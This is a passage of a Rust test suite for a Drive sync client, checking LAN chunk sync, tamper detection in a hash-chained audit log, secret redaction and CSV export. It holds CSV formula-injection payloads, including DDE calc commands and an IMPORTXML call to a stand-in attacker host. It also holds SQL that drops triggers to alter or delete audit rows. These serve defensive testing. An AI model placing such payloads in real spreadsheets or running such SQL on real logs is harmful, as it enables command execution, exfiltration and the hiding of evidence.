        "stale HMAC replay rejected by fresh server challenge nonce & unknown wire frames rejected"
            .into(),
    ))
}

fn eval_233_lan_persisted_cas_reopen() -> Result<(bool, String), Box<dyn std::error::Error>> {
    let tmp = TempDir::new()?;
    let cas_a = tmp.path().join("cas_a");
    let cas_b = tmp.path().join("cas_b");
    let cfg = FastCdcConfig::compact();
    let data = deterministic_pseudo_random(80 * 1024, 0x2330_7777);
    index_file_for_lan_serve(&cas_a, cfg, "persisted_f", &data)?;

    let srv = LanSyncServer::start(
        &cas_a,
        cfg,
        LanPeerConfig::loopback("srv", "ws-233", "psk-233"),
    )?;
    let cli = LanSyncClient::new("cli", "ws-233", "psk-233", 10)?;

    {
        let mut store_b = CdcChunkStore::open(&cas_b, cfg)?;
        let (rep1, _) = cli.pull_file_by_id(srv.addr(), &mut store_b, "persisted_f", None)?;
        if !rep1.fully_reconstructed || rep1.lan_pulled_chunks == 0 {
            srv.shutdown();
            return Ok((false, "initial LAN pull failed".into()));
        }
    }

    // Reopen CAS store from disk after process restart!
    let mut reopened = CdcChunkStore::open(&cas_b, cfg)?;
    let reconstructed = reopened.reconstruct_file("persisted_f")?;
    let (rep2, _) = cli.pull_file_by_id(srv.addr(), &mut reopened, "persisted_f", None)?;
    srv.shutdown();

    let ok = reconstructed == data
        && rep2.fully_reconstructed
        && rep2.lan_pulled_chunks == 0
        && rep2.lan_bytes_received == 0
        && rep2.local_have_chunks == rep2.unique_chunks;
    Ok((
        ok,
        format!(
            "CAS reopen verified {} bytes; subsequent pull achieved 100% local HAVE (0 LAN bytes)",
            reconstructed.len()
        ),
    ))
}

fn eval_234_lan_live_http_zero_wan_e2e() -> Result<(bool, String), Box<dyn std::error::Error>> {
    let tmp = TempDir::new()?;
    let drive = LiveMockDriveServer::start()?;
    let payload = deterministic_pseudo_random(140 * 1024, 0x2340_cafe);
    drive.seed_file(
        DriveFile::regular("f_wan_offload", "SharedPack.bin", md5_hex(&payload))
            .with_size(payload.len() as u64),
        payload.clone(),
    );

    // Peer A syncs from Drive HTTP once and serves FastCDC chunks over LAN.
    let root_a = tmp.path().join("peer_a");
    let db_a = root_a.join(".gdrive-sync.db");
    let mut client_a = DiskSyncClient::open(
        &root_a,
        &db_a,
        fast_http(&drive.base_url())?,
        SyncPlanConfig::default(),
    )?;
    client_a.sync_once()?;
    let cas_a = root_a.join(".gdrive-cas");
    let cfg = FastCdcConfig::compact();
    index_file_for_lan_serve(
        &cas_a,
        cfg,
        "f_wan_offload",
        &fs::read(root_a.join("SharedPack.bin"))?,
    )?;

    let srv = LanSyncServer::start(
        &cas_a,
        cfg,
        LanPeerConfig::loopback("peer-a", "ws-234", "psk-234"),
    )?;

    // Peer B pulls exclusively over LAN and records `lan_peer_pull` in its compliance audit chain!
    let root_b = tmp.path().join("peer_b");
    fs::create_dir_all(&root_b)?;
    let mut store_b = CdcChunkStore::open(&root_b.join(".gdrive-cas"), cfg)?;
    let mut db_b = SyncDb::open(&root_b.join(".gdrive-sync.db"))?;
    let lan_cli = LanSyncClient::new("peer-b", "ws-234", "psk-234", 10)?;
    let out_b = root_b.join("SharedPack.bin");
    let audit_ctx = LanPullAuditContext {
        actor: "peer-b@team.example",
        logical_path: "SharedPack.bin",
    };
    let pulled = lan_cli.pull_file_by_id_audited(
        srv.addr(),
        &mut store_b,
        &mut db_b,
        "f_wan_offload",
        &audit_ctx,
        Some(&out_b),
    )?;
    srv.shutdown();

    let chain = db_b.verify_compliance_audit_chain(None)?;
    let ok = pulled.report.fully_reconstructed
        && pulled.report.drive_api_bytes_downloaded == 0
        && pulled.report.wan_offload_bps == 10_000
        && fs::read(&out_b)? == payload
        && pulled
            .audit_entry
            .as_ref()
            .is_some_and(|e| e.action == AuditAction::LanPeerPull)
        && chain.valid
        && chain.total_entries == 1;
    Ok((
        ok,
        "Peer B reconstructed Drive file over LAN with 0 Drive API bytes & valid lan_peer_pull audit entry"
            .into(),
    ))
}

// ============================================================================
// Tamper-Evident Hash-Chained Compliance Audit Log Fixtures (235..=249)
// ============================================================================

fn eval_235_audit_genesis_all_ten_actions() -> Result<(bool, String), Box<dyn std::error::Error>> {
    let mut log = ComplianceAuditLog::open_in_memory()?;
    let mut prev = AUDIT_GENESIS_PREV_HASH.to_string();

    for (idx, &action) in AuditAction::all().iter().enumerate() {
        let input = ComplianceAuditInput::new(
            "auditor@corp.example",
            action,
            format!("My Drive/item_{idx}.dat"),
            sha256_hex(format!("content-{idx}").as_bytes()),
            format!("detail-{idx}"),
        )
        .with_timestamp_secs(1_750_000_000 + (idx as i64) * 30);
        let entry = log.append(&input)?;
        if entry.seq != (idx + 1) as u64 || entry.prev_hash != prev {
            return Ok((false, format!("chain link mismatch at seq {}", entry.seq)));
        }
        let expected_hash = compute_audit_entry_hash(
            &entry.prev_hash,
            entry.seq,
            &entry.timestamp,
            &entry.actor,
            entry.action.as_str(),
            &entry.path,
            &entry.content_hash,
            &entry.detail,
        );
        if entry.entry_hash != expected_hash {
            return Ok((false, format!("entry_hash mismatch at seq {}", entry.seq)));
        }
        prev = entry.entry_hash;
    }

    let report = log.verify_chain(None)?;
    let ok = report.valid
        && report.total_entries == 10
        && report.first_seq == Some(1)
        && report.last_seq == Some(10)
        && report.head_hash == prev;
    Ok((
        ok,
        format!(
            "all 10 security actions chained from genesis (seq 1..=10, head={:.12}...)",
            report.head_hash
        ),
    ))
}

fn eval_236_audit_tampered_payload_fields() -> Result<(bool, String), Box<dyn std::error::Error>> {
    let mutations = [
        (
            "actor",
            "UPDATE compliance_audit_log SET actor = 'mallory' WHERE seq = 2",
        ),
        (
            "action",
            "UPDATE compliance_audit_log SET action = 'delete' WHERE seq = 2",
        ),
        (
            "invalid_action",
            "UPDATE compliance_audit_log SET action = 'bogus_op' WHERE seq = 2",
        ),
        (
            "path",
            "UPDATE compliance_audit_log SET path = 'evil.txt' WHERE seq = 2",
        ),
        (
            "content_hash",
            "UPDATE compliance_audit_log SET content_hash = 'deadbeef' WHERE seq = 2",
        ),
        (
            "timestamp",
            "UPDATE compliance_audit_log SET timestamp = '2099-01-01T00:00:00Z' WHERE seq = 2",
        ),
        (
            "timestamp_epoch_secs",
            "UPDATE compliance_audit_log SET timestamp_epoch_secs = 12345 WHERE seq = 2",
        ),
        (
            "detail",
            "UPDATE compliance_audit_log SET detail = 'edited' WHERE seq = 2",
        ),
    ];

    for (label, sql) in mutations {
        let tmp = TempDir::new()?;
        let db_path = tmp.path().join("t.db");
        let mut log = ComplianceAuditLog::open(&db_path)?;
        for i in 1..=3 {
            log.append(
                &ComplianceAuditInput::new(
                    "alice",
                    AuditAction::Upload,
                    format!("doc_{i}.txt"),
                    format!("{i:064x}"),
                    "clean",
                )
                .with_timestamp_secs(1_750_000_000 + i * 60),
            )?;
        }
        let raw = Connection::open(&db_path)?;
        raw.execute_batch("DROP TRIGGER trg_compliance_audit_no_update;")?;
        raw.execute(sql, [])?;
        let rep = log.verify_chain(None)?;
        if rep.valid || rep.violations.is_empty() {
            return Ok((false, format!("tampering column {label} went undetected!")));
        }
    }

    Ok((
        true,
        format!(
            "all {} single-column SQLite payload tamper attacks detected by verify-chain",
            mutations.len()
        ),
    ))
}

fn eval_237_audit_deleted_rows_detected() -> Result<(bool, String), Box<dyn std::error::Error>> {
    let tmp = TempDir::new()?;

    // Case A: Delete row 1 (genesis deletion).
    let db_a = tmp.path().join("a.db");
    {
        let mut log = ComplianceAuditLog::open(&db_a)?;
        for i in 1..=4 {
            log.append(
                &ComplianceAuditInput::new("u", AuditAction::Upload, format!("f{i}"), "h", "")
                    .with_timestamp_secs(1_750_000_000 + i),
            )?;
        }
        let raw = Connection::open(&db_a)?;
        raw.execute_batch("DROP TRIGGER trg_compliance_audit_no_delete;")?;
        raw.execute("DELETE FROM compliance_audit_log WHERE seq = 1", [])?;
        let rep = log.verify_chain(None)?;
        if rep.valid
            || !rep
                .violations
                .iter()
                .any(|v| matches!(v, AuditChainViolation::GenesisPrevHashMismatch { .. }))
        {
            return Ok((false, "row-1 deletion not caught as genesis break".into()));
        }
    }

    // Case B: Delete middle row 2 (gap + broken prev_hash link).
    let db_b = tmp.path().join("b.db");
    {
        let mut log = ComplianceAuditLog::open(&db_b)?;
        for i in 1..=4 {
            log.append(
                &ComplianceAuditInput::new("u", AuditAction::Download, format!("f{i}"), "h", "")
                    .with_timestamp_secs(1_750_000_000 + i),
            )?;
        }
        let raw = Connection::open(&db_b)?;
        raw.execute_batch("DROP TRIGGER trg_compliance_audit_no_delete;")?;
        raw.execute("DELETE FROM compliance_audit_log WHERE seq = 2", [])?;
        let rep = log.verify_chain(None)?;
        let has_gap = rep.violations.iter().any(|v| {
            matches!(
                v,
                AuditChainViolation::SequenceGap {
                    expected_seq: 2,
                    actual_seq: 3
                }
            )
        });
        let has_link = rep
            .violations
            .iter()
            .any(|v| matches!(v, AuditChainViolation::BrokenPrevHashLink { seq: 3, .. }));
        if rep.valid || !has_gap || !has_link {
            return Ok((
                false,
                "middle row deletion missing gap or link violation".into(),
            ));
        }
    }

    // Case C: Delete row 2 AND renumber seq 3->2, 4->3 (sophisticated cover-up attempt).
    let db_c = tmp.path().join("c.db");
    {
        let mut log = ComplianceAuditLog::open(&db_c)?;
        for i in 1..=4 {
            log.append(
                &ComplianceAuditInput::new("u", AuditAction::Trash, format!("f{i}"), "h", "")
                    .with_timestamp_secs(1_750_000_000 + i),
            )?;
        }
        let raw = Connection::open(&db_c)?;
        raw.execute_batch(
            "DROP TRIGGER trg_compliance_audit_no_delete;
             DROP TRIGGER trg_compliance_audit_no_update;",
        )?;
        raw.execute("DELETE FROM compliance_audit_log WHERE seq = 2", [])?;
        raw.execute(
            "UPDATE compliance_audit_log SET seq = seq - 1 WHERE seq > 2",
            [],
        )?;
        let rep = log.verify_chain(None)?;
        if rep.valid || rep.violations.is_empty() {
            return Ok((false, "delete+renumber attack went undetected".into()));
        }
    }

    Ok((
        true,
        "deleted row 1, deleted middle row, and delete+renumber cover-up all caught by verify-chain"
            .into(),
    ))
}

fn eval_238_audit_reordered_rows_detected() -> Result<(bool, String), Box<dyn std::error::Error>> {
    let mut log = ComplianceAuditLog::open_in_memory()?;
    let mut entries = Vec::new();
    for i in 1..=4 {
        entries.push(
            log.append(
                &ComplianceAuditInput::new(
                    "alice",
                    AuditAction::Upload,
                    format!("step_{i}.txt"),
                    format!("{i:064x}"),
                    "",
                )
                .with_timestamp_secs(1_750_000_000 + i * 10),
            )?,
        );
    }

    let mut raw_rows: Vec<gdrive_desktop_core::RawComplianceAuditRow> = entries
        .into_iter()
        .map(|e| gdrive_desktop_core::RawComplianceAuditRow {
            seq: e.seq as i64,
            timestamp: e.timestamp,
            timestamp_epoch_secs: e.timestamp_epoch_secs,
            actor: e.actor,
            action: e.action.as_str().to_string(),
            path: e.path,
            content_hash: e.content_hash,
            detail: e.detail,
            prev_hash: e.prev_hash,
            entry_hash: e.entry_hash,
        })
        .collect();

    // Swap rows 2 and 3 in ordering.
    raw_rows.swap(1, 2);
    let rep_swap = verify_raw_audit_rows(&raw_rows, None);

    // Also swap their seq numbers so seq appears monotonic 1,2,3,4 while order is still swapped.
    raw_rows[1].seq = 2;
    raw_rows[2].seq = 3;
    let rep_renum = verify_raw_audit_rows(&raw_rows, None);

    let ok = !rep_swap.valid
        && !rep_swap.violations.is_empty()
        && !rep_renum.valid
        && !rep_renum.violations.is_empty();
    Ok((
        ok,
        format!(
            "row reordering caught (direct swap: {} violations, renumbered swap: {} violations)",
            rep_swap.violations.len(),
            rep_renum.violations.len()
        ),
    ))
}

fn eval_239_audit_sqlite_append_only_triggers() -> Result<(bool, String), Box<dyn std::error::Error>>
{
    let tmp = TempDir::new()?;
    let db_path = tmp.path().join("triggers.db");
    let mut log = ComplianceAuditLog::open(&db_path)?;
    log.append(
        &ComplianceAuditInput::new("alice", AuditAction::Upload, "f.txt", "h1", "ok")
            .with_timestamp_secs(1_750_000_000),
    )?;

    let raw = Connection::open(&db_path)?;
    let upd_err = raw.execute(
        "UPDATE compliance_audit_log SET detail = 'hacked' WHERE seq = 1",
        [],
    );
    let del_err = raw.execute("DELETE FROM compliance_audit_log WHERE seq = 1", []);
    let chain = log.verify_chain(None)?;

    let ok = upd_err.is_err() && del_err.is_err() && chain.valid && chain.total_entries == 1;
    Ok((
        ok,
        "SQLite BEFORE UPDATE and BEFORE DELETE append-only triggers actively abort mutations"
            .into(),
    ))
}

fn eval_240_audit_tail_truncation_anchor() -> Result<(bool, String), Box<dyn std::error::Error>> {
    let tmp = TempDir::new()?;
    let db_path = tmp.path().join("anchor.db");
    let mut log = ComplianceAuditLog::open(&db_path)?;
    for i in 1..=6 {
        log.append(
            &ComplianceAuditInput::new("alice", AuditAction::Upload, format!("f_{i}"), "h", "")
                .with_timestamp_secs(1_750_000_000 + i),
        )?;
    }
    let anchor: AuditChainAnchor = log.head_anchor()?;
    if !log.verify_chain(Some(&anchor))?.valid {
        return Ok((false, "valid anchor check failed".into()));
    }

    // Attacker drops trigger and truncates tail rows 5..=6.
    let raw = Connection::open(&db_path)?;
    raw.execute_batch("DROP TRIGGER trg_compliance_audit_no_delete;")?;
    raw.execute("DELETE FROM compliance_audit_log WHERE seq >= 5", [])?;

    let rep = log.verify_chain(Some(&anchor))?;
    let caught = !rep.valid
        && rep.anchor_verified == Some(false)
        && rep.violations.iter().any(|v| {
            matches!(
                v,
                AuditChainViolation::AnchorMismatch {
                    expected_seq: 6,
                    actual_seq: 4,
                    ..
                }
            )
        });
    Ok((
        caught,
        "tail truncation (seq 6 -> 4) detected immediately via external AuditChainAnchor".into(),
    ))
}

fn eval_241_audit_filter_since_action_actor_path(
) -> Result<(bool, String), Box<dyn std::error::Error>> {
    let mut log = ComplianceAuditLog::open_in_memory()?;
    let t0 = parse_utc_iso8601("2026-10-01T00:00:00Z")?;
    let inputs = [
        ComplianceAuditInput::new("alice", AuditAction::Upload, "Finance/q1.xlsx", "h1", "")
            .with_timestamp_secs(t0),
        ComplianceAuditInput::new("bob", AuditAction::AclDenied, "Legal/nda.pdf", "h2", "")
            .with_timestamp_secs(t0 + 86_400),
        ComplianceAuditInput::new(
            "alice",
            AuditAction::VaultEncrypt,
            "Finance/keys.bin",
            "h3",
            "",
        )
        .with_timestamp_secs(t0 + 2 * 86_400),
        ComplianceAuditInput::new(
            "carol",
            AuditAction::LanPeerPull,
            "Finance/model.bin",
            "h4",
            "",
        )
        .with_timestamp_secs(t0 + 3 * 86_400),
    ];
    log.append_batch(&inputs)?;

    let q1 = log.query(&AuditQueryFilter {
        since: Some("2026-10-02".into()),
        until: Some("2026-10-03T23:59:59Z".into()),
        ..AuditQueryFilter::default()
    })?;
    let q2 = log.query(&AuditQueryFilter {
        actions: vec![AuditAction::VaultEncrypt, AuditAction::LanPeerPull],
        path_prefix: Some("Finance/".into()),
        ..AuditQueryFilter::default()
    })?;
    let q3 = log.query(&AuditQueryFilter {
        actor: Some("alice".into()),
        limit: Some(1),
        ..AuditQueryFilter::default()
    })?;

    let ok = q1.len() == 2
        && q1[0].seq == 2
        && q1[1].seq == 3
        && q2.len() == 2
        && q2[0].action == AuditAction::VaultEncrypt
        && q2[1].action == AuditAction::LanPeerPull
        && q3.len() == 1
        && q3[0].seq == 1;
    Ok((
        ok,
        "since/until ISO-8601 + multi-action + actor + path-prefix + limit queries verified".into(),
    ))
}

fn eval_242_audit_export_json_jsonl_csv() -> Result<(bool, String), Box<dyn std::error::Error>> {
    let mut log = ComplianceAuditLog::open_in_memory()?;
    log.append(
        &ComplianceAuditInput::new(
            "alice@corp.example",
            AuditAction::SemanticMerge,
            "Team/Report, \"Final\" (café).md",
            sha256_hex(b"merged"),
            "merged 2 hunks\ncleanly",
        )
        .with_timestamp_secs(1_760_000_000),
    )?;
    log.append(
        &ComplianceAuditInput::new(
            "bob@corp.example",
            AuditAction::ConflictCopy,
            "Team/notes.txt",
            sha256_hex(b"copy"),
            "preserved",
        )
        .with_timestamp_secs(1_760_000_100),
    )?;

    let entries = log.query(&AuditQueryFilter::default())?;
    let json = export_audit_entries(&entries, AuditExportFormat::Json)?;
    let parsed_json: Vec<gdrive_desktop_core::ComplianceAuditEntry> = serde_json::from_str(&json)?;

    let jsonl = export_audit_entries(&entries, AuditExportFormat::Jsonl)?;
    let jsonl_lines: Vec<gdrive_desktop_core::ComplianceAuditEntry> = jsonl
        .lines()
        .map(serde_json::from_str)
        .collect::<Result<_, _>>()?;

    let csv = export_audit_entries(&entries, AuditExportFormat::Csv)?;
    let ok = parsed_json == entries
        && jsonl_lines == entries
        && csv.starts_with(
            "seq,timestamp,actor,action,path,content_hash,detail,prev_hash,entry_hash\n",
        )
        && csv.contains("\"Team/Report, \"\"Final\"\" (café).md\"")
        && csv.contains("\"merged 2 hunks\ncleanly\"");
    Ok((
        ok,
        "JSON, JSONL, and RFC 4180 CSV exports round-trip cleanly with commas, quotes, newlines, and UTF-8"
            .into(),
    ))
}

fn eval_243_audit_csv_formula_injection() -> Result<(bool, String), Box<dyn std::error::Error>> {
    let payloads = [
        "=CMD|' /C calc'!A0",
        "+2+3*cmd|' /C calc'!A0",
        "-2+3+cmd|' /C calc'!A0",
        "@SUM(1+1)*cmd|' /C calc'!A0",
        "\t=HYPERLINK(\"http://evil.example\",\"click\")",
        "\r=1+1",
        "   =IMPORTXML(\"http://attacker\",\"//secret\")",
        "\n+1+1",
        "=1+1,\"quoted\"",
    ];

    for p in &payloads {
        let cell = sanitize_csv_formula_cell(p);
        if !is_rendered_csv_cell_formula_safe(&cell) || !cell.starts_with("\"'") {
            return Ok((
                false,
                format!("formula payload NOT neutralized: {p:?} -> {cell:?}"),
            ));
        }
    }

    let mut log = ComplianceAuditLog::open_in_memory()?;
    for (i, p) in payloads.iter().enumerate() {
        log.append(
            &ComplianceAuditInput::new(*p, AuditAction::Upload, *p, "h", *p)
                .with_timestamp_secs(1_760_000_000 + i as i64),
        )?;
    }
    let csv = log.export(&AuditQueryFilter::default(), AuditExportFormat::Csv)?;
    let no_raw_formula = !csv.contains(",=CMD") && !csv.contains(",+2+3") && !csv.contains(",@SUM");
    let has_neutralized =
        csv.contains("\"'=CMD|") && csv.contains("\"'+2+3") && csv.contains("\"'@SUM");
    Ok((
        no_raw_formula && has_neutralized,
        format!(
            "all {} OWASP CWE-1236 CSV formula-injection payloads neutralized safely",
            payloads.len()
        ),
    ))
}

fn eval_244_audit_secret_redaction_and_chain() -> Result<(bool, String), Box<dyn std::error::Error>>
{
    let mut log = ComplianceAuditLog::open_in_memory()?;
    let secret_tok = "ya29.SUPER_SECRET_BEARER_TOKEN_244";
    let secret_ref = "1//0gREFRESH_SECRET_244";
    let e = log.append(
        &ComplianceAuditInput::new(
            format!("user Authorization: Bearer {secret_tok}"),
            AuditAction::Upload,
            "My Drive/notes.txt",
            "abc123",
            format!("refresh_token={secret_ref} client_secret=CS_244_SECRET"),
        )
        .with_timestamp_secs(1_760_000_000),
    )?;
    let json = log.export(&AuditQueryFilter::default(), AuditExportFormat::Json)?;
    let csv = log.export(&AuditQueryFilter::default(), AuditExportFormat::Csv)?;
    let chain = log.verify_chain(None)?;

    let ok = !json.contains(secret_tok)
        && !json.contains(secret_ref)
        && !json.contains("CS_244_SECRET")
        && !csv.contains(secret_tok)
        && e.actor.contains(REDACTED_SECRET)
        && e.detail.contains(REDACTED_SECRET)
        && chain.valid;
    Ok((
        ok,
        "OAuth Bearer/refresh/client_secret patterns redacted before hashing with 100% valid chain"
            .into(),
    ))
}

fn eval_245_audit_iso8601_utc_and_leap_years() -> Result<(bool, String), Box<dyn std::error::Error>>
{
    let vectors = [
        (0i64, "1970-01-01T00:00:00Z"),
        (951_782_400, "2000-02-29T00:00:00Z"),
        (1_709_251_199, "2024-02-29T23:59:59Z"),
        (1_796_896_800, "2026-12-10T10:00:00Z"),
    ];
    for (epoch, iso) in vectors {
        if format_utc_iso8601(epoch) != iso || parse_utc_iso8601(iso)? != epoch {
            return Ok((false, format!("ISO-8601 mismatch for {epoch}/{iso}")));
        }
    }
    let frac = parse_utc_iso8601("2026-12-10T10:00:00.987Z")?;
    let tz = parse_utc_iso8601("2026-12-10T12:00:00+02:00")?;
    let date_only = parse_utc_iso8601("2026-12-10")?;
    let bad_leap = parse_utc_iso8601("2025-02-29T00:00:00Z").is_err();
    let bad_month = parse_utc_iso8601("2026-13-01T00:00:00Z").is_err();
    let bad_hour = parse_utc_iso8601("2026-12-10T24:00:00Z").is_err();

    let ok = frac == 1_796_896_800
        && tz == 1_796_896_800
        && date_only == 1_796_860_800
        && bad_leap
        && bad_month
        && bad_hour;
    Ok((
        ok,
        "pure-Rust UTC ISO-8601 leap-year, fractional, offset, and invalid-date checks verified"
            .into(),
    ))
}

fn eval_246_audit_persistence_reopen_and_empty(
) -> Result<(bool, String), Box<dyn std::error::Error>> {
    let tmp = TempDir::new()?;
    let db_path = tmp.path().join("reopen.db");

    {
        let log = ComplianceAuditLog::open(&db_path)?;
        let empty_rep = log.verify_chain(None)?;
        if !empty_rep.valid
            || empty_rep.total_entries != 0
            || empty_rep.head_hash != AUDIT_GENESIS_PREV_HASH
        {
            return Ok((false, "empty chain verification failed".into()));
        }
    }

    for round in 1..=3i64 {
        let mut log = ComplianceAuditLog::open(&db_path)?;
        log.append(
            &ComplianceAuditInput::new(
                "svc",
                AuditAction::Upload,
                format!("r{round}.bin"),
                "h",
                "",
            )
            .with_timestamp_secs(1_760_000_000 + round),
        )?;
    }

    let final_log = ComplianceAuditLog::open(&db_path)?;
    let rep = final_log.verify_chain(None)?;
    let ok =
        rep.valid && rep.total_entries == 3 && rep.first_seq == Some(1) && rep.last_seq == Some(3);
    Ok((
        ok,
        "empty genesis state + continuous chain across 3 SQLite WAL close/reopen cycles verified"
            .into(),
    ))
}

fn eval_247_audit_live_sync_all_events() -> Result<(bool, String), Box<dyn std::error::Error>> {
    let tmp = TempDir::new()?;
    let drive = LiveMockDriveServer::start()?;

    drive.register_shared_drive(
        SharedDrive::new("sd_ro", "ReadOnlyCorp").with_role(SharedDriveRole::Reader),
    );
    let mut ro_f = DriveFile::regular("f_ro", "Policy.txt", md5_hex(b"policy-v1")).with_size(9);
    ro_f.drive_id = Some("sd_ro".into());
    ro_f.parents = vec!["sd_ro".into()];
    ro_f.capabilities = Some(FileCapabilities::read_only());
    drive.seed_file(ro_f, b"policy-v1".to_vec());

    let base_json = br#"{"a":1,"b":2}"#;
    drive.seed_file(
        DriveFile::regular("f_json", "settings.json", md5_hex(base_json))
            .with_size(base_json.len() as u64),
        base_json.to_vec(),
    );
    drive.seed_file(
        DriveFile::regular("f_conf", "conflict.bin", md5_hex(b"base-bin")).with_size(8),
        b"base-bin".to_vec(),
    );
    drive.seed_file(
        DriveFile::regular("f_del", "old.txt", md5_hex(b"bye")).with_size(3),
        b"bye".to_vec(),
    );

    let root = tmp.path().join("client");
    let db_path = root.join(".gdrive-sync.db");
    let cfg = SyncPlanConfig {
        semantic_auto_merge: true,
        ..SyncPlanConfig::default()
    };
    let mut client = DiskSyncClient::open(&root, &db_path, fast_http(&drive.base_url())?, cfg)?;
    client.db_mut().set_account_id("corp@example.com")?;

    // Round 1: Downloads.
    client.sync_once()?;

    // Round 2: Upload + ACL denied + SemanticMerge + ConflictCopy + Trash!
    fs::write(root.join("My Drive/brand_new.txt"), b"hello-upload")?;
    fs::write(
        root.join("Shared Drives/ReadOnlyCorp/Policy.txt"),
        b"forged",
    )?;
    fs::write(root.join("My Drive/settings.json"), br#"{"a":10,"b":2}"#)?;
    let remote_json = br#"{"a":1,"b":20}"#;
    drive.seed_file(
        DriveFile::regular("f_json", "settings.json", md5_hex(remote_json))
            .with_size(remote_json.len() as u64),
        remote_json.to_vec(),
    );
    fs::write(root.join("My Drive/conflict.bin"), b"local-bin-edit")?;
    drive.seed_file(
        DriveFile::regular("f_conf", "conflict.bin", md5_hex(b"remote-bin-edit")).with_size(15),
        b"remote-bin-edit".to_vec(),
    );
    drive.trash_file("f_del");
    client.sync_once()?;

    // Round 3: Trigger mass_delete_tripped with strict 10% breaker!
    let strict_cfg = SyncPlanConfig {
        max_delete_percent: Some(10),
        ..SyncPlanConfig::default()
    };
    let mut client2 =
        DiskSyncClient::open(&root, &db_path, fast_http(&drive.base_url())?, strict_cfg)?;
    fs::remove_file(root.join("My Drive/brand_new.txt"))?;
    fs::remove_file(root.join("My Drive/settings.json"))?;
    let breaker_err = client2.sync_once();
    let breaker_tripped = matches!(
        breaker_err,
        Err(GDriveError::MassDeleteCircuitBreaker { .. })
    );

    let entries = client2
        .db()
        .query_compliance_audit(&AuditQueryFilter::default())?;
    let actions: BTreeSet<AuditAction> = entries.iter().map(|e| e.action).collect();
    let verify = client2.db().verify_compliance_audit_chain(None)?;

    let ok = breaker_tripped
        && verify.valid
        && actions.contains(&AuditAction::Download)
        && actions.contains(&AuditAction::Upload)
        && actions.contains(&AuditAction::Trash)
        && actions.contains(&AuditAction::SemanticMerge)
        && actions.contains(&AuditAction::ConflictCopy)
        && actions.contains(&AuditAction::AclDenied)
        && actions.contains(&AuditAction::MassDeleteTripped);
    Ok((
        ok,
        format!(
            "live HTTP sync recorded {} chained entries covering 7 sync audit actions; verify_chain=valid",
            verify.total_entries
        ),
    ))
}

fn eval_248_audit_vault_and_lan_pull_chain() -> Result<(bool, String), Box<dyn std::error::Error>> {
    let tmp = TempDir::new()?;
    let cas_a = tmp.path().join("cas_a");
    let cas_b = tmp.path().join("cas_b");
    let db_path = tmp.path().join("unified.db");
    let cfg = FastCdcConfig::compact();

    let (vault, _) = EncryptedVault::init_new(
        "Vault",
        "pass-248",
        &VaultInitOptions {
            kdf_iterations: 1_000,
            ..VaultInitOptions::default()
        },
    )?;

    let mut db = SyncDb::open(&db_path)?;
    let (ct, _, e_vault) = vault.encrypt_bytes_audited(
        &mut db,
        "alice@corp.example",
        "Vault/payroll.xlsx",
        b"CONFIDENTIAL_PAYROLL_PAYLOAD_2026",
    )?;

    // Serve encrypted ciphertext over LAN and pull it into Peer B's CAS recording `lan_peer_pull` in the same chain!
    index_file_for_lan_serve(&cas_a, cfg, "vault_blob_1", &ct)?;
    let srv = LanSyncServer::start(
        &cas_a,
        cfg,
        LanPeerConfig::loopback("peer-a", "ws-248", "psk-248"),
    )?;
    let cli = LanSyncClient::new("peer-b", "ws-248", "psk-248", 10)?;
    let mut store_b = CdcChunkStore::open(&cas_b, cfg)?;
    let ctx = LanPullAuditContext {
        actor: "peer-b@corp.example",
        logical_path: "Vault/payroll.xlsx",
    };
    let pulled = cli.pull_file_by_id_audited(
        srv.addr(),
        &mut store_b,
        &mut db,
        "vault_blob_1",
        &ctx,
        None,
    )?;
    srv.shutdown();

    let (pt, _) = vault.decrypt_bytes(pulled.reconstructed_bytes.as_deref().unwrap_or(&[]))?;
    let rep = db.verify_compliance_audit_chain(None)?;

    let ok = pt == b"CONFIDENTIAL_PAYROLL_PAYLOAD_2026"
        && e_vault.action == AuditAction::VaultEncrypt
        && pulled.audit_entry.as_ref().is_some_and(|e| {
            e.action == AuditAction::LanPeerPull && e.prev_hash == e_vault.entry_hash
        })
        && rep.valid
        && rep.total_entries == 2;
    Ok((
        ok,
        "unified hash chain links vault_encrypt -> lan_peer_pull with zero-knowledge ciphertext round-trip"
            .into(),
    ))
}

fn eval_249_audit_large_chain_5000() -> Result<(bool, String), Box<dyn std::error::Error>> {
    let tmp = TempDir::new()?;
    let db_path = tmp.path().join("chain_5000.db");
    let mut log = ComplianceAuditLog::open(&db_path)?;

    let actions = AuditAction::all();
    let inputs: Vec<ComplianceAuditInput> = (0..5_000usize)
        .map(|i| {
            ComplianceAuditInput::new(
                "daemon@corp.example",
                actions[i % actions.len()],
                format!("My Drive/batch/file_{i:05}.bin"),
                format!("{i:064x}"),
                "",
            )
            .with_timestamp_secs(1_760_000_000 + i as i64)
        })
        .collect();

    let t_append = Instant::now();
    log.append_batch(&inputs)?;
    let append_ms = t_append.elapsed().as_millis();

    let t_verify = Instant::now();
    let rep_ok = log.verify_chain(None)?;
    let verify_ms = t_verify.elapsed().as_millis();

    // Flip 1 character at entry #2500 -> verify_chain MUST catch exact seq 2500!
    let raw = Connection::open(&db_path)?;
    raw.execute_batch("DROP TRIGGER trg_compliance_audit_no_update;")?;
    raw.execute(
        "UPDATE compliance_audit_log SET path = 'My Drive/batch/file_02499_TAMPERED.bin' WHERE seq = 2500",
        [],
    )?;
    let rep_bad = log.verify_chain(None)?;
    let caught_2500 = !rep_bad.valid
        && rep_bad
            .violations
            .iter()
            .any(|v| matches!(v, AuditChainViolation::EntryHashMismatch { seq: 2500, .. }));

    // Generous 30s budget for 2-core Ubuntu debug CI runner.
    let ok = rep_ok.valid
        && rep_ok.total_entries == 5_000
        && caught_2500
        && append_ms < 30_000
        && verify_ms < 30_000;
    Ok((
        ok,
        format!(
            "5,000-entry chain appended in {append_ms} ms, verified in {verify_ms} ms; seq #2500 1-char tamper caught"
        ),
    ))
}

fn eval_250_pass11_full_stack_e2e() -> Result<(bool, String), Box<dyn std::error::Error>> {
    let tmp = TempDir::new()?;
    let drive = LiveMockDriveServer::start()?;

    // 1. Seed Drive v3 with a shared binary artifact & a read-only Shared Drive document.
    let artifact = deterministic_pseudo_random(160 * 1024, 0x2500_cafe);
    drive.seed_file(
        DriveFile::regular("f_release", "ReleaseBundle.tar", md5_hex(&artifact))
            .with_size(artifact.len() as u64),
        artifact.clone(),
    );
    drive.register_shared_drive(
        SharedDrive::new("sd_audit", "AuditVault").with_role(SharedDriveRole::Reader),
    );
    let mut ro =
        DriveFile::regular("f_ro_250", "Compliance.pdf", md5_hex(b"SOC2-2026")).with_size(9);
    ro.drive_id = Some("sd_audit".into());
    ro.parents = vec!["sd_audit".into()];
